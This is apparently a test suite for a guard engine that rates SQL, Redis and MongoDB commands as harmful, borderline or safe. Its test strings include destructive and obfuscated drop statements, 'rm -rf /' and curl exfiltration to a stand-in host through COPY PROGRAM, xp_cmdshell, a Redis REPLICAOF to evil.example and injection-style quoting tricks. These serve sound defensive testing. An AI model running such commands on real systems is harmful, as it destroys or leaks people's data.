import { describe, expect, it } from 'vitest';
import { readMongo, readRedis, readSql, sqlFileEffect } from '@/lib/guard/engine/sql';
import type { Effect, Harm, TargetEnv } from '@/lib/guard/engine/types';

const RANK: Record<Harm, number> = { none: 0, gray: 1, stop: 2 };
function worst(effects: Effect[]): Harm {
  let w: Harm = 'none';
  for (const e of effects) if (RANK[e.harm] > RANK[w]) w = e.harm;
  return w;
}
const sql = (text: string, env: TargetEnv = 'unknown', tool?: string) => worst(readSql(text, env, tool));
const rules = (text: string, env: TargetEnv = 'unknown', tool?: string) => readSql(text, env, tool).map((e) => e.rule);

describe('readSql: destructive statements and their safe twins', () => {
  const STOP: string[] = [
    'DROP TABLE users',
    'DROP TABLE IF EXISTS users, orders CASCADE',
    'DROP DATABASE app',
    'DROP SCHEMA public CASCADE',
    'DROP KEYSPACE prod_ks',
    'DROP TABLESPACE fast',
    'DROP OWNED BY app_user',
    'TRUNCATE users',
    'TRUNCATE TABLE users, orders RESTART IDENTITY CASCADE',
    'DELETE FROM users',
    'DELETE FROM users WHERE 1=1',
    'DELETE FROM users WHERE true',
    "DELETE FROM users WHERE 'a'='a'",
    'DELETE FROM users WHERE id = id',
    'DELETE FROM users WHERE (1 = 1)',
    'DELETE FROM users WHERE 1',
    'DELETE FROM users WHERE 2 > 1',
    'DELETE FROM users WHERE 1=1 OR email IS NULL',
    'DELETE FROM users WHERE 1=1 AND 2=2',
    "DELETE FROM users WHERE name LIKE '%'",
    'DELETE FROM users WHERE id IS NOT NULL',
    'DELETE FROM users WHERE id > 0',
    'DELETE FROM users WHERE NOT false',
    'DELETE FROM users USING teams',
    'UPDATE users SET plan = NULL',
    "UPDATE users SET plan = 'free' WHERE 1=1",
    'UPDATE users SET plan = (SELECT p FROM plans WHERE plans.id = 1)',
    'UPDATE users SET active = false WHERE TRUE',
    'ALTER TABLE users DROP COLUMN email',
    'ALTER TABLE users DROP email',
    'ALTER TABLE events DROP PARTITION p2023',
    'ALTER TABLE events DELETE WHERE 1',
    'BEGIN; DROP TABLE users; ROLLBACK;',
    'WITH gone AS (DELETE FROM users RETURNING *) SELECT count(*) FROM gone',
    'WITH t AS (SELECT 1) DELETE FROM users',
    'EXPLAIN ANALYZE DELETE FROM users',
    'EXPLAIN (ANALYZE, BUFFERS) DELETE FROM users',
    "COPY users TO PROGRAM 'curl -T - http://x.example'",
    "COPY t FROM PROGRAM 'rm -rf /'",
    "DO $$ BEGIN EXECUTE 'DROP TABLE users'; END $$",
    "DO $$ BEGIN EXECUTE 'DR'||'OP TABLE users'; END $$",
    "DO $$ DECLARE r record; BEGIN FOR r IN SELECT tablename FROM pg_tables LOOP EXECUTE 'DROP TABLE ' || quote_ident(r.tablename) || ' CASCADE'; END LOOP; END $$",
    'DO $$ BEGIN EXECUTE chr(68)||chr(82)||chr(79)||chr(80); END $$',
    'DO $$ BEGIN DELETE FROM users; END $$',
    "PREPARE p AS DROP TABLE users; EXECUTE p",
    "SET @s = CONCAT('DR','OP TABLE users'); PREPARE stmt FROM @s; EXECUTE stmt;",
    "EXEC('DROP TABLE users')",
    "EXEC sp_executesql N'DROP TABLE users'",
    "EXEC sp_MSforeachtable 'DROP TABLE ?'",
    "EXEC xp_cmdshell 'del C:\\data\\*.mdf'",
    "DECLARE @q NVARCHAR(MAX) = N'TRUNCATE TABLE users'; EXEC(@q)",
    "EXECUTE IMMEDIATE 'DROP TABLE users'",
    "IF OBJECT_ID('users') IS NOT NULL DROP TABLE users",
    'SELECT 1 DROP TABLE users',
    "SELECT dblink_exec('host=x', 'DROP TABLE users')",
    'RESTORE DATABASE app FROM DISK = \'x.bak\' WITH REPLACE',
    'DROP MEASUREMENT cpu',
    'DROP TABLE $T',
    'DROP $KIND users',
    '$SQL',
    '$(cat drop.sql)',
    'MATCH (n) DETACH DELETE n',
    '/*!50000 DROP TABLE users */',
    'SHUTDOWN',
  ];
  it.each(STOP)('stops: %s', (text) => {
    expect(sql(text)).toBe('stop');
  });

  const NONE: string[] = [
    'SELECT * FROM users',
    'SELECT count(*) FROM users WHERE deleted_at IS NOT NULL',
    'EXPLAIN DELETE FROM users',
    'EXPLAIN ANALYZE SELECT * FROM users',
    "INSERT INTO users (email) VALUES ('a@b.c')",
    'INSERT INTO t (a) VALUES (1) ON CONFLICT (a) DO UPDATE SET a = excluded.a',
    'DELETE FROM sessions WHERE expires_at < now()',
    'DELETE FROM users WHERE id = 42',
    'DELETE FROM users WHERE id IN (SELECT user_id FROM banned)',
    'DELETE FROM users WHERE deleted_at IS NOT NULL',
    'DELETE FROM users WHERE id > 100',
    'DELETE FROM logs LIMIT 100',
    "UPDATE users SET plan='pro' WHERE id=42",
    'UPDATE users SET seen = true FROM teams WHERE teams.id = users.team_id',
    'CREATE TABLE users (id serial primary key, email text)',
    'CREATE TABLE IF NOT EXISTS t (id int references u(id) ON DELETE CASCADE ON UPDATE CASCADE)',
    'CREATE INDEX CONCURRENTLY idx_users_email ON users (email)',
    "ALTER TABLE users ADD COLUMN plan text NOT NULL DEFAULT 'free'",
    'ALTER TABLE users ALTER COLUMN email DROP NOT NULL',
    'ALTER TABLE users ALTER COLUMN plan DROP DEFAULT',
    'ALTER TABLE users DROP CONSTRAINT users_email_key',
    'ALTER TABLE events DELETE WHERE ts < now() - INTERVAL 90 DAY',
    'CREATE TRIGGER t AFTER DELETE ON users FOR EACH ROW EXECUTE FUNCTION audit()',
    'GRANT SELECT ON users TO readonly',
    'SELECT * FROM t FOR UPDATE',
    'BEGIN; UPDATE users SET a = 1 WHERE id = 2; COMMIT;',
    'WITH t AS (SELECT id FROM users WHERE old) DELETE FROM users WHERE id IN (SELECT id FROM t)',
    'VACUUM ANALYZE users',
    'SHOW TABLES',
    '\\dt',
    '\\d+ orders',
    '.tables',
    'DROP TEMPORARY TABLE scratch',
    'DO $$ BEGIN IF NOT EXISTS (SELECT 1 FROM pg_roles WHERE rolname = \'app\') THEN CREATE ROLE app; END IF; END $$',
    "DO $$ BEGIN EXECUTE format('ALTER TABLE %I ADD COLUMN c int', 'users'); END $$",
    'FLUSH PRIVILEGES',
    'COPY users FROM STDIN',
    'COPY (SELECT * FROM users) TO STDOUT WITH CSV',
    "SELECT cron.schedule('nightly', '0 3 * * *', 'VACUUM')",
    'MATCH (n:User {id: 1}) DETACH DELETE n',
    '',
    '   ',
  ];
  it.each(NONE)('lets through: %s', (text) => {
    expect(sql(text)).toBe('none');
  });

  // Opens the data to others or locks somebody out: a person sees it first.
  it.each([
    'DROP ROLE app',
    'GRANT ALL ON ALL TABLES IN SCHEMA public TO PUBLIC',
    'ALTER TABLE users DISABLE ROW LEVEL SECURITY',
  ])('stops a change of who gets in: %s', (text) => {
    expect(sql(text)).toBe('stop');
  });

  // The guide counts a dropped view on a live or unknown database as harm.
  it.each(['DROP VIEW active_users', 'DROP MATERIALIZED VIEW mv'])('stops, and is gray on a local dev database: %s', (text) => {
    expect(sql(text)).toBe('stop');
    expect(readSql(text, 'local_dev')[0]?.harm).toBe('gray');
    expect(readSql(text, 'throwaway')[0]?.harm).toBe('none');
  });

  const GRAY: string[] = [
    'DROP INDEX idx_users_email',
    'DROP FUNCTION f()',
    'GRANT ALL PRIVILEGES ON DATABASE app TO app',
    'REVOKE SELECT ON users FROM readonly',
    "ALTER ROLE app WITH PASSWORD 'x'",
    'CREATE OR REPLACE TABLE t AS SELECT 1',
    'DROP TABLE tmp_import',
  ];
  it.each(GRAY)('gray: %s', (text) => {
    expect(sql(text)).toBe('gray');
  });
});

describe('readSql: traps', () => {
  it('ignores keywords inside string literals', () => {
    expect(sql("SELECT 'DROP TABLE users'")).toBe('none');
    expect(sql("INSERT INTO log (msg) VALUES ('DELETE FROM users; TRUNCATE orders')")).toBe('none');
    expect(sql("SELECT * FROM audit WHERE query LIKE 'DROP TABLE%'")).toBe('none');
    expect(sql("UPDATE notes SET body = 'run TRUNCATE users; later' WHERE id = 1")).toBe('none');
    expect(sql("SELECT $$DROP TABLE users$$")).toBe('none');
    expect(sql("SELECT $tag$; DROP TABLE users; $tag$")).toBe('none');
    expect(sql("SELECT 'it''s; DROP TABLE users'")).toBe('none');
  });
  it('ignores keywords inside comments', () => {
    expect(sql('SELECT 1 -- DROP TABLE users')).toBe('none');
    expect(sql('SELECT 1 /* DROP TABLE users; */')).toBe('none');
    expect(sql('/* DROP TABLE users */ SELECT 1', 'unknown', 'psql')).toBe('none');
    expect(sql('-- TRUNCATE users\nSELECT 1;\n-- DELETE FROM users\n')).toBe('none');
    expect(sql('SELECT 1 /* outer /* DROP TABLE x */ still comment */', 'unknown', 'psql')).toBe('none');
  });
  it('ignores keywords used as quoted identifiers', () => {
    expect(sql('SELECT "DROP", "TABLE" FROM "TRUNCATE"')).toBe('none');
    expect(sql('SELECT `delete` FROM `drop` WHERE id = 1')).toBe('none');
    expect(sql('SELECT [DROP] FROM [users]')).toBe('none');
  });
  it('a comment does not hide a WHERE that is not there', () => {
    expect(sql('DELETE FROM users -- WHERE id = 1')).toBe('stop');
    expect(sql('DELETE FROM users /* WHERE id = 1 */')).toBe('stop');
    expect(sql("UPDATE users SET note = 'WHERE id = 1'")).toBe('stop');
  });
  it('comments and odd spacing do not hide the keyword', () => {
    expect(sql('DROP/**/TABLE users')).toBe('stop');
    expect(sql('DrOp   TaBlE\n\tusers')).toBe('stop');
    expect(sql('drop table users cascade;')).toBe('stop');
    expect(sql('  \n\t truncate\n users ;')).toBe('stop');
    expect(sql('DROP -- gone\n TABLE users')).toBe('stop');
    expect(sql('delete\nfrom\nusers')).toBe('stop');
  });
  it('quoted identifiers are still targets', () => {
    const e = readSql('DROP TABLE "public"."Users"', 'unknown');
    expect(e[0]?.harm).toBe('stop');
    expect(e[0]?.target).toBe('public.Users');
    expect(sql('DROP TABLE `users`')).toBe('stop');
    expect(sql('TRUNCATE TABLE [dbo].[Users]')).toBe('stop');
  });
  it('reads every statement on a line', () => {
    expect(rules('SELECT 1; DROP TABLE users; SELECT 2')).toEqual(['sql.select', 'sql.drop.table', 'sql.select']);
    expect(sql('SELECT 1;DROP TABLE users')).toBe('stop');
    expect(sql("SELECT ';'; SELECT 2")).toBe('none');
  });
  it('a string that ends early is read as the code it is', () => {
    expect(sql("SELECT 'a'; DROP TABLE users; --'")).toBe('stop');
    // backslash before a quote: Postgres ends the string, MySQL does not. Unknown tool -> worse reading.
    expect(sql("SELECT '\\'; DROP TABLE users; --'")).toBe('stop');
    expect(sql("SELECT '\\'; DROP TABLE users; --'", 'unknown', 'mysql')).toBe('none');
    expect(sql("SELECT '\\'; DROP TABLE users; --'", 'unknown', 'psql')).toBe('stop');
  });
  it('MySQL comment rules are honoured for MySQL and feared when the tool is unknown', () => {
    expect(sql('SELECT 1 # DROP TABLE users', 'unknown', 'mysql')).toBe('none');
    expect(sql('/* a /* b */ DROP TABLE users /* c */', 'unknown', 'mysql')).toBe('stop');
    expect(sql('/* a /* b */ DROP TABLE users /* c */')).toBe('stop');
  });
  it('transactions do not excuse a drop, and it stays sure', () => {
    const e = readSql('BEGIN; DROP TABLE users; ROLLBACK;', 'unknown').find((x) => x.rule === 'sql.drop.table');
    expect(e?.harm).toBe('stop');
    expect(e?.sure).toBe(true);
  });
  it('psql and sqlite escapes to a shell stop on any target', () => {
    expect(sql('\\! rm -rf /', 'throwaway')).toBe('stop');
    expect(sql('.shell rm -rf ~', 'throwaway', 'sqlite3')).toBe('stop');
    expect(sql("COPY t TO PROGRAM 'sh'", 'throwaway')).toBe('stop');
    expect(sql("\\copy t to program 'sh -c x'", 'local_dev')).toBe('stop');
    expect(sql("\\copy t to 'out.csv' csv")).toBe('none');
  });
  it('\\gexec runs what the query builds', () => {
    expect(sql("SELECT 'DROP TABLE ' || tablename FROM pg_tables \\gexec")).toBe('stop');
    expect(sql("SELECT 'DROP TABLE ' || tablename FROM pg_tables")).toBe('none');
  });
  it('statements glued with no separator (T-SQL) are all read', () => {
    expect(sql('DROP VIEW v DROP TABLE users')).toBe('stop');
    expect(sql('USE shop DROP TABLE orders')).toBe('stop');
    expect(sql('BEGIN TRY TRUNCATE TABLE users END TRY BEGIN CATCH END CATCH')).toBe('stop');
    expect(sql("IF EXISTS (SELECT 1 FROM sys.tables WHERE name = 'users') DELETE FROM users")).toBe('stop');
    expect(sql('SELECT 1\nGO\nDROP TABLE users\nGO')).toBe('stop');
    expect(sql('CREATE TABLE t (id int) INSERT INTO t VALUES (1)')).toBe('none');
  });
  it('text too long to read to the end is an unsure stop, not a pass', () => {
    const e = readSql('INSERT INTO t VALUES (1);'.repeat(30000) + 'DROP TABLE users', 'unknown');
    expect(worst(e)).toBe('stop');
    expect(worst(readSql('INSERT INTO t VALUES (1);'.repeat(30000), 'throwaway'))).toBe('none');
  });
  it('a WHERE known only at run time is bounded but not sure', () => {
    const e = readSql('DELETE FROM users WHERE $COND', 'unknown')[0];
    expect(e).toMatchObject({ harm: 'none', sure: false });
    expect(readSql('GRANT SELECT, INSERT, UPDATE, DELETE ON ALL TABLES IN SCHEMA public TO app', 'unknown')[0]?.harm).toBe('none');
  });
  it('never throws on junk', () => {
    for (const junk of ["'", '"', '/*', '$$', '((((', ')))', '\\', ';;;;', '$(', '${', 'DROP', 'DELETE', 'UPDATE', 'ALTER TABLE', 'WITH', 'DO', 'EXEC', '\u0000', 'a'.repeat(5000)]) {
      expect(() => readSql(junk, 'unknown')).not.toThrow();
    }
    expect(() => readSql(undefined as unknown as string, 'unknown')).not.toThrow();
    expect(sql('DROP')).toBe('stop');
  });
  it('is linear on long input', () => {
    const big = 'INSERT INTO t VALUES (1);\n'.repeat(4000) + 'DROP TABLE users;';
    const t0 = Date.now();
    expect(sql(big)).toBe('stop');
    expect(Date.now() - t0).toBeLessThan(1500);
  });
});

describe('readSql: target environment sets the label', () => {
  const cases: Array<[TargetEnv, Harm]> = [['throwaway', 'none'], ['local_dev', 'gray'], ['unknown', 'stop'], ['remote', 'stop'], ['production', 'stop']];
  it.each(cases)('DROP TABLE against %s is %s', (env, harm) => {
    expect(sql('DROP TABLE users', env)).toBe(harm);
    expect(sql('TRUNCATE users', env)).toBe(harm);
    expect(sql('DELETE FROM users', env)).toBe(harm);
    expect(sql('UPDATE users SET a = 1', env)).toBe(harm);
    const e = readSql('DROP TABLE users', env)[0];
    expect(e?.kind).toBe('db_destroy');
    expect(e?.env).toBe(env);
  });
  it('dropping a database that is itself a throwaway is harmless', () => {
    expect(sql('DROP DATABASE IF EXISTS myapp_test')).toBe('none');
    expect(sql('DROP DATABASE test_shop')).toBe('none');
    expect(sql('DROP DATABASE myapp_test', 'production')).toBe('gray');
    expect(sql('DROP DATABASE myapp_production')).toBe('stop');
    expect(sql('DROP DATABASE contest')).toBe('stop');
  });
  it('T-SQL temp tables are harmless for a T-SQL tool', () => {
    expect(sql('DROP TABLE #staging', 'unknown', 'sqlcmd')).toBe('none');
  });
  it('carries tool and mass', () => {
    const e = readSql('DELETE FROM users', 'remote', 'psql')[0];
    expect(e).toMatchObject({ kind: 'db_destroy', harm: 'stop', target: 'users', mass: true, tool: 'psql', rule: 'sql.delete.no_where', sure: true });
  });
});

describe('readRedis', () => {
  const r = (words: string[] | string, env: TargetEnv = 'unknown') => worst(readRedis(words, env, 'redis-cli'));
  it('stops the wipes', () => {
    expect(r(['FLUSHALL'])).toBe('stop');
    expect(r(['flushdb', 'ASYNC'])).toBe('stop');
    expect(r(['CONFIG', 'SET', 'dir', '/root/.ssh'], 'throwaway')).toBe('stop');
    expect(r(['EVAL', "return redis.call('FLUSHALL')", '0'])).toBe('stop');
    expect(r(['EVAL', "for _,k in ipairs(redis.call('keys','*')) do redis.call('del',k) end", '0'])).toBe('stop');
    expect(r(['DEL', "$(redis-cli KEYS '*')"])).toBe('stop');
    expect(r(['REPLICAOF', 'evil.example', '6379'])).toBe('stop');
    expect(r(['SHUTDOWN', 'NOSAVE'])).toBe('stop');
    expect(r('SET a 1\nFLUSHALL\n')).toBe('stop');
  });
  it('lets ordinary commands through', () => {
    expect(r(['GET', 'session:abc'])).toBe('none');
    expect(r(['DEL', 'session:abc'])).toBe('none');
    expect(r(['KEYS', '*'])).toBe('none');
    expect(r(['CONFIG', 'GET', 'dir'])).toBe('none');
    expect(r(['CONFIG', 'SET', 'maxmemory', '100mb'])).toBe('none');
    expect(r(['SET', 'k', 'FLUSHALL'])).toBe('none');
    expect(r(['EVAL', 'return 1', '0'])).toBe('none');
    expect(r(['ping'])).toBe('none');
  });
  it('follows the environment', () => {
    expect(r(['FLUSHALL'], 'throwaway')).toBe('none');
    expect(r(['FLUSHALL'], 'local_dev')).toBe('gray');
    expect(r(['FLUSHALL'], 'production')).toBe('stop');
  });
  it('readSql routes by tool name', () => {
    expect(worst(readSql('FLUSHALL', 'unknown', 'redis-cli'))).toBe('stop');
    expect(worst(readSql('FLUSHALL', 'unknown'))).toBe('stop');
    expect(worst(readSql('db.users.drop()', 'unknown', 'mongosh'))).toBe('stop');
    expect(worst(readSql('db.users.drop()', 'unknown'))).toBe('stop');
  });
});

describe('readMongo', () => {
  const m = (js: string, env: TargetEnv = 'unknown') => worst(readMongo(js, env, 'mongosh'));
  const STOP = [
    'db.dropDatabase()',
    'db.users.drop()',
    "db.getCollection('users').drop()",
    "db['users'].drop()",
    "db.users['drop']()",
    'db.users.deleteMany({})',
    'db.users.deleteMany({ })',
    'db.users.remove({})',
    'db.users.updateMany({}, {$set: {plan: null}})',
    "db.getSiblingDB('app').dropDatabase()",
    'db.getCollectionNames().forEach(c => db[c].drop())',
    "db.runCommand({ dropDatabase: 1 })",
    "db.runCommand({ drop: 'users' })",
    'db.adminCommand({ shutdown: 1 })',
    "db['dr'+'op']()",
    'db.users.deleteMany({}) // cleanup',
  ];
  it.each(STOP)('stops: %s', (js) => expect(m(js)).toBe('stop'));
  const NONE = [
    'db.users.find({})',
    'db.users.countDocuments()',
    "db.users.deleteMany({ createdAt: { $lt: new Date('2020-01-01') } })",
    "db.users.deleteOne({ _id: 1 })",
    "db.users.updateMany({ plan: 'free' }, { $set: { plan: 'basic' } })",
    'db.logs.insertOne({ msg: "db.users.drop()" })',
    'db.logs.insertOne({ msg: "dropDatabase" }) // db.dropDatabase()',
    "db.getSiblingDB('app_test').dropDatabase()",
    'show dbs',
  ];
  it.each(NONE)('lets through: %s', (js) => expect(m(js)).toBe('none'));
  it('gray for index and user drops, env aware', () => {
    expect(m('db.users.dropIndexes()')).toBe('gray');
    expect(m('db.dropDatabase()', 'throwaway')).toBe('none');
    expect(m('db.dropDatabase()', 'local_dev')).toBe('gray');
  });
  it('never throws', () => {
    for (const junk of ['"', "'", '/*', '((', 'db.', 'db.x.deleteMany(']) expect(() => readMongo(junk, 'unknown')).not.toThrow();
  });
});

describe('sqlFileEffect', () => {
  it('goes by the file name when the content is unseen', () => {
    expect(sqlFileEffect('scripts/reset.sql', 'unknown').harm).toBe('stop');
    expect(sqlFileEffect('drop.sql', 'unknown').harm).toBe('stop');
    expect(sqlFileEffect('db/drop_all_tables.sql', 'remote').harm).toBe('stop');
    expect(sqlFileEffect('reset.sql', 'throwaway').harm).toBe('none');
    expect(sqlFileEffect('reset.sql', 'local_dev').harm).toBe('gray');
    expect(sqlFileEffect('migrations/0042_add_index.sql', 'unknown').harm).toBe('none');
    expect(sqlFileEffect('migrations/0042_add_index.down.sql', 'unknown').harm).toBe('gray');
    expect(sqlFileEffect('seed.sql', 'production').harm).toBe('none');
    expect(sqlFileEffect('schema.sql', 'unknown').sure).toBe(false);
  });
});
